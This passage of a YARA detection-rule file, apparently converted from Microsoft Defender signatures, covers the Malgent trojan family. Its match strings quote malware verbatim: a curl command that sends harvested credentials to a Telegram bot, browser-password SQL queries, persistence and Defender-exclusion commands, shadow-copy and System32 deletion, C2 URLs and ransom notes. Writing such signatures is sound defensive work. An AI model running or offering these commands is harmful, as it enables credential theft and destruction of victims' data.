    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "6"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "schtasks /create /tn \"System update\" /sc onlogon /rl highest /f /tr \"C:\\temp\\extract\\PsExec.exe -accepteula -d -i -s C:\\temp\\extract\\AutoHotkey64.exe C:\\temp\\extract\\new_link.ahk\"" ascii //weight: 3
        $x_3_2 = "/c echo QWERTY1234566 | \"C:\\Program Files (x86)\\AnyDesk\\AnyDesk.exe\" --set-password _unattended_access" ascii //weight: 3
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_77
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "26"
        strings_accuracy = "High"
    strings:
        $x_2_1 = "HelloPayload" ascii //weight: 2
        $x_2_2 = "HwInfoPayload" ascii //weight: 2
        $x_2_3 = "IpInfoPayload" ascii //weight: 2
        $x_2_4 = "NetInfoPayload" ascii //weight: 2
        $x_2_5 = "RegReadPayload" ascii //weight: 2
        $x_2_6 = "FileListPayload" ascii //weight: 2
        $x_2_7 = "RegWritePayload" ascii //weight: 2
        $x_2_8 = "RegDeletePayload" ascii //weight: 2
        $x_2_9 = "RegReadResultPayload" ascii //weight: 2
        $x_3_10 = "FileUploadPayload" ascii //weight: 3
        $x_3_11 = "Hello sent. Waiting for commands" wide //weight: 3
        $x_2_12 = "Remote action error:" wide //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_78
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "15"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "SELECT origin_url,username_value,password_value FROM logins" ascii //weight: 3
        $x_3_2 = "SELECT host_key,name,encrypted_value FROM cookies" ascii //weight: 3
        $x_2_3 = "Passwords\\Browser.txt" ascii //weight: 2
        $x_2_4 = "browser %s: legacy=%d v20=%d" ascii //weight: 2
        $x_1_5 = "taskkill /f /im %s" ascii //weight: 1
        $x_2_6 = "schtasks /create /tn \"%s\" /tr \"%s\" /sc once /st 00:00 /ru \"NT AUTHORITY\\SYSTEM\" /f" ascii //weight: 2
        $x_2_7 = "aud_dpapi.bin" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_79
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "10"
        strings_accuracy = "High"
    strings:
        $x_2_1 = "$passwordLine = $profileInfo | Select-String \"Key Content\"" ascii //weight: 2
        $x_3_2 = "Add-Content $out \"$ssidFormatted`t$password\" -Encoding UTF8" ascii //weight: 3
        $x_2_3 = "cmdkey /list | Out-String | Add-Content $out -Encoding UTF8" ascii //weight: 2
        $x_3_4 = "curl.exe -k https://api.telegram.org/bot$env:USERTOKEN/sendDocument -F chat_id=$env:USERID -F document=@$out" ascii //weight: 3
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_80
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "19"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "DecryptChromePassword" ascii //weight: 3
        $x_2_2 = "steal_chrome" wide //weight: 2
        $x_3_3 = "Chrome database, Local State, and Master Key exfiltrated successfully." wide //weight: 3
        $x_3_4 = "ExfiltrateFileAndSend" ascii //weight: 3
        $x_2_5 = "RecordAudioAndSend" ascii //weight: 2
        $x_2_6 = "TakeAndSendScreenshot" ascii //weight: 2
        $x_2_7 = "RunShellCommand" ascii //weight: 2
        $x_2_8 = "DownloadAndExecute" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_81
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "9"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "Software\\Microsoft\\Windows\\CurrentVersion\\narratio\\reverseredes" wide //weight: 3
        $x_3_2 = "Software\\Microsoft\\Windows\\CurrentVersion\\Tilsvrge\\Crumbed" wide //weight: 3
        $x_3_3 = "polissoir chromiferous.exe" wide //weight: 3
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_82
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "17"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "steal: enter admin=%d local='%s' appdata='%s'" ascii //weight: 3
        $x_3_2 = "steal: profile %s pw=%u ck=%u hs=%u v20=%d st=%d" ascii //weight: 3
        $x_3_3 = "v20: cng openkey fail (chromekey1 not in user or machine ksp)" ascii //weight: 3
        $x_2_4 = "Wallets/Inventory.txt" ascii //weight: 2
        $x_2_5 = "Passwords.txt" ascii //weight: 2
        $x_2_6 = "uac: hklm runkey set (admin path)" ascii //weight: 2
        $x_2_7 = "uac: wrote DisableAntiSpyware policy (legacy, may be ignored)" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_83
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "8"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "C:\\Program Files (x86)\\cannibalising\\yiaosteib.txt" ascii //weight: 3
        $x_3_2 = "C:\\Program Files\\corrigenda\\driewuiasts" wide //weight: 3
        $x_2_3 = "4pfe7ws7s0a1ph5m3kpsq3okqcC:\\ProgramData\\SystemInformer\\fryelsoosmits.cfgi351p4mby0foxsmfc1vqsyjqm6m55rtkbpc7c8bctcwhy20tztfn4qx5qj6j-wo4y4kfna4h2f0iv7fuxjnjhyuhorhbf4t" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_84
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "14"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "SELECT origin_url, username_value, password_value FROM logins" ascii //weight: 3
        $x_3_2 = "SELECT host_key, name, encrypted_value FROM cookies" ascii //weight: 3
        $x_3_3 = "schtasks.exe /Create /F /TN \"WinDocSys\" /SC ONLOGON /RU SYSTEM /TR \"\\\"%s\\\" /sys\"" ascii //weight: 3
        $x_3_4 = "schtasks.exe /Create /F /TN \"WinDocSvc\" /SC ONLOGON /RL HIGHEST /TR \"\\\"%s\\\" /elev\"" ascii //weight: 3
        $x_2_5 = "Global\\WdHostMtx" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_85
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "10"
        strings_accuracy = "High"
    strings:
        $x_2_1 = "SELECT origin_url,username_value,password_value FROM logins" ascii //weight: 2
        $x_3_2 = "%s\\Mozilla\\Firefox\\Profiles\\%s\\storage\\default\\https+++discord.com\\ls\\data.sqlite" wide //weight: 3
        $x_3_3 = "/api/agent/upload?dl=%hs" wide //weight: 3
        $x_2_4 = "uploaded zip %zu bytes (%u entries)" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_86
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "18"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "https://135.181.53.67/stage/" wide //weight: 3
        $x_3_2 = "usage: shellas <cmd>" wide //weight: 3
        $x_3_3 = "usage: fetch <name> <dest>" wide //weight: 3
        $x_3_4 = "hvnc: CDP never came up" wide //weight: 3
        $x_2_5 = "desktop: stream ws up, frames will flow" wide //weight: 2
        $x_2_6 = "WalletsAndTokens" ascii //weight: 2
        $x_2_7 = "SelfHollow" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_87
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "19"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "[+] payload: thread started (rx pages)" ascii //weight: 3
        $x_2_2 = "[!] downgrade unavailable, hosting payload in guard" ascii //weight: 2
        $x_2_3 = "[+] downgrade: spawned child at reduced IL" ascii //weight: 2
        $x_3_4 = "[+] uac: handed over to elevated instance" ascii //weight: 3
        $x_3_5 = "[+] install: copies + persistence done" ascii //weight: 3
        $x_2_6 = "[+] heal: copy A restored" ascii //weight: 2
        $x_2_7 = "[+] heal: copy B restored" ascii //weight: 2
        $x_2_8 = "[x] anti-debug: debugger present, standing down" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_88
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "24"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "HarvestCredentials" ascii //weight: 3
        $x_3_2 = "RunStealer" ascii //weight: 3
        $x_3_3 = "SELECT origin_url,username_value,password_value FROM logins" wide //weight: 3
        $x_2_4 = "[+] Edge cookies extracted" wide //weight: 2
        $x_2_5 = "[+] Chrome cookies extracted" wide //weight: 2
        $x_3_6 = "SendCredentials" ascii //weight: 3
        $x_3_7 = "SendKeylogs" ascii //weight: 3
        $x_3_8 = "StartKeylogger" ascii //weight: 3
        $x_2_9 = "TakeScreenshot" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_89
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "9"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "(immutable/backup/hijack/shadow fallbacks failed; hijack:" ascii //weight: 3
        $x_3_2 = "ElevatorDecryptAppBoundKey returned empty (no detail)" ascii //weight: 3
        $x_2_3 = "Content-Disposition: form-data; name=\"files[0]\"; filename=\"chrome_dump.txt\"" ascii //weight: 2
        $x_2_4 = "discord apps: 0, token candidates: 0" ascii //weight: 2
        $x_2_5 = "init failed: No Chromium Local State found (Chrome/Edge/Brave/Opera/Vivaldi/Chromium) under LOCALAPPDATA (scanned 1 profiles)" ascii //weight: 2
        $x_1_6 = "chrome_stealer" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (
            ((1 of ($x_3_*) and 3 of ($x_2_*))) or
            ((2 of ($x_3_*) and 1 of ($x_2_*) and 1 of ($x_1_*))) or
            ((2 of ($x_3_*) and 2 of ($x_2_*))) or
            (all of ($x*))
        )
}

rule Trojan_Win32_Malgent_2147976556_90
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "31"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "StealBrowserCredentials" ascii //weight: 3
        $x_3_2 = "DecryptChromiumPassword" ascii //weight: 3
        $x_2_3 = "SELECT origin_url, username_value, password_value FROM logins" wide //weight: 2
        $x_3_4 = "StealAppCredentials" ascii //weight: 3
        $x_3_5 = "ExtractDiscordTokens" ascii //weight: 3
        $x_3_6 = "ExtractSlackTokens" ascii //weight: 3
        $x_2_7 = "StealTelegram" ascii //weight: 2
        $x_2_8 = "StealSteam" ascii //weight: 2
        $x_2_9 = "ZipAndSend" ascii //weight: 2
        $x_3_10 = "SendFileToDiscord" ascii //weight: 3
        $x_3_11 = "SendFileToControlChannel" ascii //weight: 3
        $x_2_12 = "AES-256 exfil encrypted" wide //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_91
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "11"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "https://sc-crypt.xyz/iso/p/JqI6EY0hFQPD" wide //weight: 3
        $x_2_2 = "ZMINIT.DAT" wide //weight: 2
        $x_2_3 = "[!] decrypted payload is neither MSI nor EXE" wide //weight: 2
        $x_2_4 = "[+] payload written to %s" wide //weight: 2
        $x_2_5 = "msiexec /i \"%s\" /qn /norestart MSIFASTINSTALL=7 REBOOT=ReallySuppress" wide //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_92
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "12"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "Script execution disabled (set SVC_ALLOW_SCRIPT_EXEC=1 to override)" ascii //weight: 3
        $x_3_2 = "Unsigned update rejected: sha256 hash is required" ascii //weight: 3
        $x_3_3 = "gaming/garenaitchdbitch.dbgaming/itchSpotifyprefsapps/spotifySteamDesktopAuthenticatormaFiles.maFile" ascii //weight: 3
        $x_3_4 = "RobloxGlobalBasicSettings_13.xmlRobloxCookies.dat" ascii //weight: 3
        $x_2_5 = ")Update: failed to write launcher script:" ascii //weight: 2
        $x_2_6 = "WindowsSyncAssistant.exe" wide //weight: 2
        $x_1_7 = "Cookies must be a JSON array" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (
            ((3 of ($x_3_*) and 1 of ($x_2_*) and 1 of ($x_1_*))) or
            ((3 of ($x_3_*) and 2 of ($x_2_*))) or
            ((4 of ($x_3_*))) or
            (all of ($x*))
        )
}

rule Trojan_Win32_Malgent_2147976556_93
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "12"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "machine_idpositionsizekit_starlinkmodel_starlinkphone_contacttelegram_contactsubscription_debtusage_durationhas_cabinet_accessstarlink-v2[insider] failed to set insider working directory:" ascii //weight: 3
        $x_3_2 = "starlink-check-list" wide //weight: 3
        $x_2_3 = "starlink_v2.pdb" ascii //weight: 2
        $x_1_4 = "A__CHANNEL__:" ascii //weight: 1
        $x_1_5 = "(Get-WmiObject win32_computersystemproduct).uuid" ascii //weight: 1
        $x_1_6 = "(Get-WmiObject win32_processor).processorid" ascii //weight: 1
        $x_1_7 = "(Get-WmiObject win32_baseboard).serialnumber" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_94
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "10"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "Local\\sd-seat-v2-close-" wide //weight: 3
        $x_3_2 = "server ok (passwordless github-parity localhost)" wide //weight: 3
        $x_3_3 = "loginsync inject: " wide //weight: 3
        $x_3_4 = "ShadowDesk child-session injector" wide //weight: 3
        $x_3_5 = "GuiPassword pack query ret=" wide //weight: 3
        $x_1_6 = "ConnectToChildSession=true hr=0x" wide //weight: 1
        $x_1_7 = "browser auto-inject -> " wide //weight: 1
    condition:
        (filesize < 20MB) and
        (
            ((3 of ($x_3_*) and 1 of ($x_1_*))) or
            ((4 of ($x_3_*))) or
            (all of ($x*))
        )
}

rule Trojan_Win32_Malgent_2147976556_95
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "11"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "your files have been encrypted and to decrypt them enter the code" wide //weight: 3
        $x_2_2 = "EncryptFile" ascii //weight: 2
        $x_1_3 = "TargetExts" ascii //weight: 1
        $x_2_4 = "Local\\RansomDoneFlag" wide //weight: 2
        $x_2_5 = "schtasks /Create /F /SC ONLOGON /TN \"WindowsSecurityHealth\" /TR \"\\\"" wide //weight: 2
        $x_1_6 = "schtasks /Delete /F /TN \"WindowsSecurityHealth\"" wide //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_96
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "18"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "vssadmin delete shadows /all /quiet >nul 2>&1" ascii //weight: 3
        $x_3_2 = "wbadmin delete catalog -quiet >nul 2>&1" ascii //weight: 3
        $x_3_3 = "It seems that your files have been encrypted." ascii //weight: 3
        $x_3_4 = "takeown /f C:\\Windows\\System32 /r /d y >nul 2>&1 & icacls C:\\Windows\\System32 /grant *S-1-5-32-544:F /t /c >nul 2>&1 & del /f /s /q C:\\Windows\\System32\\*.* >nul 2>&1 & rmdir /s /q C:\\Windows\\System32 >nul 2>&1 & shutdown /r /f /t 0" ascii //weight: 3
        $x_2_5 = "Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System" ascii //weight: 2
        $x_2_6 = "DisableTaskMgr" ascii //weight: 2
        $x_2_7 = "DisableRegistryTools" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_97
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "12"
        strings_accuracy = "High"
    strings:
        $x_2_1 = "Add-MpPreference -ExclusionPath $path -ErrorAction SilentlyContinue | Out-Null" ascii //weight: 2
        $x_2_2 = "if (Download-FileWithRetries -url $exeUrl -output $exePath) {" ascii //weight: 2
        $x_2_3 = "Set-ItemProperty -Path $exePath -Name Attributes -Value \"Hidden\" -Force -ErrorAction SilentlyContinue | Out-Null" ascii //weight: 2
        $x_2_4 = "$action = New-ScheduledTaskAction -Execute $exePath -ErrorAction SilentlyContinue" ascii //weight: 2
        $x_2_5 = "$trigger = New-ScheduledTaskTrigger -AtLogOn -ErrorAction SilentlyContinue" ascii //weight: 2
        $x_2_6 = "Register-ScheduledTask -TaskName \"WindowsUpdateService\" `" ascii //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_98
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "8"
        strings_accuracy = "High"
    strings:
        $x_2_1 = "/api/rig/enroll" wide //weight: 2
        $x_2_2 = "guard: rdp session, miner suspended" ascii //weight: 2
        $x_2_3 = "schtasks /Create /TN RtkAudioWatch /SC MINUTE /MO 5 /RU SYSTEM /RL HIGHEST /F /TR \"%s\" >nul 2>&1" wide //weight: 2
        $x_2_4 = "'fc-m4.exe';Add-MpPreference -ExclusionProcess 'krig-miner.exe';Add-MpPreference -ExclusionProcess 'RAVCpl64.exe'}catch{}\"" wide //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_99
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "22"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "HarvestBrowserAsync" ascii //weight: 3
        $x_3_2 = "CollectCookiesAsync" ascii //weight: 3
        $x_2_3 = "chrome.passwordsPrivate" wide //weight: 2
        $x_2_4 = "getSavedPasswordList" wide //weight: 2
        $x_3_5 = "P.requestPlaintextPassword(id, 'VIEW')," wide //weight: 3
        $x_3_6 = "o: (a.url || a.signonRealm || u.signonRealm || (typeof u === 'string' ? u : '')) || '' });" wide //weight: 3
        $x_2_7 = "wallet-seed.txt" wide //weight: 2
        $x_2_8 = "wallet seed phrase" wide //weight: 2
        $x_2_9 = "[*] delivery unconfirmed, spooled for a later run" wide //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_100
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "11"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "\\\",\\\"inline\\\":true},{\\\"name\\\":\\\"Action\\\",\\\"value\\\":\\\"BSOD Triggered\\\",\\\"inline\\\":true}],\\\"footer\\\":{\\\"text\\\":\\\"Luzix Stark Security System\\\"}}]}" ascii //weight: 3
        $x_3_2 = "Luzix Stark | facebook.com/justluzixknx" ascii //weight: 3
        $x_3_3 = "TeamSpeak was closed. All memory patches have been reverted." ascii //weight: 3
        $x_2_4 = "{\\\"embeds\\\":[{\\\"title\\\":\\\"Screenshot 30sec\\\",\\\"color\\\":3447003,\\\"fields\\\":[{\\\"name\\\":\\\"Computer\\\",\\\"value\\\":\\\"" ascii //weight: 2
        $x_2_5 = "{\\\"embeds\\\":[{\\\"title\\\":\\\"!!! SECURITY BREACH DETECTED !!!\\\",\\\"description\\\":\\\"An attempt to crack or debug the software has been blocked.\\\",\\\"color\\\":15158332,\\\"fields\\\":[{\\\"name\\\":\\\"Reason\\\",\\\"value\\\":\\\"" ascii //weight: 2
        $x_1_6 = "{\\\"embeds\\\":[{\\\"title\\\":\\\"Injection Log\\\",\\\"color\\\":" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (
            ((2 of ($x_3_*) and 2 of ($x_2_*) and 1 of ($x_1_*))) or
            ((3 of ($x_3_*) and 1 of ($x_2_*))) or
            (all of ($x*))
        )
}

rule Trojan_Win32_Malgent_2147976556_101
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "11"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "UacStage --probe | --cleanup | --exec64=<cmd>   UAC stage probe / disarm / elevated run" wide //weight: 3
        $x_3_2 = "channel: SILENT-EXEC (in-process client command engine -> hidden launch of the staged payload)" wide //weight: 3
        $x_3_3 = "worm image not resolvable (no --worm-exe / --payload-file / staged Telemetry.exe)" wide //weight: 3
        $x_2_4 = "rollback (restore pristine backups, remove the injected bridge)" wide //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_102
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "24"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "vssadmin delete shadows /all /quiet >nul 2>&1" ascii //weight: 3
        $x_3_2 = "wmic shadowcopy delete /nointeractive >nul 2>&1" ascii //weight: 3
        $x_3_3 = "reg add \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\SystemRestore\" /v DisableSR /t REG_DWORD /d 1 /f >nul 2>&1" ascii //weight: 3
        $x_3_4 = "powershell -WindowStyle Hidden -Command \"Get-ComputerRestorePoint | Delete-ComputerRestorePoint -Confirm:$false\" >nul 2>&1" ascii //weight: 3
        $x_2_5 = "Your documents, photos, databases, videos, source code and all important data are locked" wide //weight: 2
        $x_2_6 = "with military-grade encryption (AES-256-GCM + RSA-2048)." wide //weight: 2
        $x_2_7 = "The private key is stored only on our servers." wide //weight: 2
        $x_2_8 = "If the timer reaches zero the private key will be permanently deleted and recovery will be impossible." wide //weight: 2
        $x_2_9 = "AlvixLocker" wide //weight: 2
        $x_2_10 = "AlvixEncrypted" wide //weight: 2
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win32_Malgent_2147976556_103
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win32/Malgent!atmn"
        threat_id = "2147976556"
        type = "Trojan"
        platform = "Win32: Windows 32-bit platform"
        family = "Malgent"
        severity = "Critical"
        info = "atmn: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "7"
        strings_accuracy = "High"
    strings:
        $x_3_1 = "ZapretRKN.exe" ascii //weight: 3
        $x_2_2 = "ZapretRKN -" wide //weight: 2
        $x_2_3 = "C:\\install.bat" ascii //weight: 2
        $x_1_4 = "cmd.exe" wide //weight: 1
    condition:
        (filesize < 20MB) and
        (
